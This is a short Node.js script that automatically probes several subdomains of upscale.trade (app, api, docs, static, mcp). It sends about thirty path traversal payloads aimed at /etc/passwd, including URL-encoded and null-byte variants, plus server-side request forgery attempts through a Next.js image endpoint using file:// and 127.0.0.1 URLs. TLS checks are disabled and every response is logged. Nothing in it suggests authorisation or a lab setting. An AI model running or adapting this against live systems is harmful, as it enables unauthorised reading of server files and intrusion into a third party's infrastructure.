const https=require('https');
function req(host,path,ct){return new Promise(r=>{
 const q=https.request({host,port:443,path,method:'GET',rejectUnauthorized:false,headers:{'user-agent':'Mozilla/5.0','accept':ct||'*/*'}},res=>{
  let b='';res.on('data',d=>b+=d);res.on('end',()=>r({s:res.statusCode,l:b.length,ct:res.headers['content-type']||'',loc:res.headers.location||'',b:b.slice(0,140).replace(/[\r\n]+/g,' ')}));});
 q.on('error',e=>r({s:'ERR',b:String(e).slice(0,90)}));q.setTimeout(20000,()=>{q.destroy();r({s:'TIMEOUT',b:''})});q.end();});}
const C=encodeURIComponent;
const opt=(u)=>'/_next/image;.png?url='+C(u)+'&w=64&q=75';
const tests=[
 ['app.upscale.trade','/api/certificates/3e1aea2d-1fe5-45db-9f23-c166a890f463/image?userDisplayName=../../../../etc/passwd'],
 ['app.upscale.trade','/api/certificates/3e1aea2d-1fe5-45db-9f23-c166a890f463/image?userDisplayName=%2Fetc%2Fpasswd'],
 ['app.upscale.trade','/api/certificates/..%2f..%2f..%2fetc%2fpasswd/image?userDisplayName=x'],
 ['app.upscale.trade','/api/certificates/3e1aea2d-1fe5-45db-9f23-c166a890f463%00/image?userDisplayName=x'],
 ['app.upscale.trade','/api/positions/../../../../etc/passwd/image'],
 ['app.upscale.trade','/api/share/certificate/../../../../etc/passwd'],
 ['app.upscale.trade','/api/share/position/../../../../etc/passwd'],
 ['app.upscale.trade','/api/static/%2e%2e/%2e%2e/etc/passwd'],
 ['app.upscale.trade','/api/../etc/passwd'],
 ['app.upscale.trade','/api/%2e%2e/%2e%2e/etc/passwd'],
 ['app.upscale.trade','/assets/../../etc/passwd'],
 ['app.upscale.trade','/assets/..%2f..%2fetc%2fpasswd'],
 ['upscale.trade',opt('file:///etc/passwd')],
 ['upscale.trade',opt('http://127.0.0.1/etc/passwd')],
 ['upscale.trade',opt('https://app.upscale.trade/api/../../etc/passwd')],
 ['upscale.trade','/api/revalidate?path=../../etc/passwd'],
 ['upscale.trade','/_next/static/../../etc/passwd'],
 ['upscale.trade','/api/llms?path=../../etc/passwd'],
 ['upscale.trade','/%2e%2e/%2e%2e/etc/passwd'],
 ['docs.upscale.trade','/_next/static/../../etc/passwd'],
 ['docs.upscale.trade','/../../etc/passwd'],
 ['static.upscale.trade','/../etc/passwd'],
 ['static.upscale.trade','/..%2f..%2fetc%2fpasswd'],
 ['static.upscale.trade','/translate/../../etc/passwd'],
 ['static.upscale.trade','/translate/%2e%2e/%2e%2e/etc/passwd'],
 ['api.upscale.trade','/../../etc/passwd'],
 ['api.upscale.trade','/%2e%2e/%2e%2e/etc/passwd'],
 ['api.upscale.trade','/api-docs-json/../../etc/passwd'],
 ['api.upscale.trade','/openapi.json/../../etc/passwd'],
 ['mcp.upscale.trade','/../../etc/passwd'],
 ['app.upscale.trade','/api/share/certificate/3e1aea2d-1fe5-45db-9f23-c166a890f463?ref=../../../etc/passwd'],
 ['app.upscale.trade','/api/telegram-sharing/certificate']
];
(async()=>{for(const [h,p] of tests){const r=await req(h,p);console.log('P',h,p.slice(0,90),'->',r.s,r.l,r.ct,'|',r.loc.slice(0,60),'|',r.b);await new Promise(x=>setTimeout(x,2600));}})();
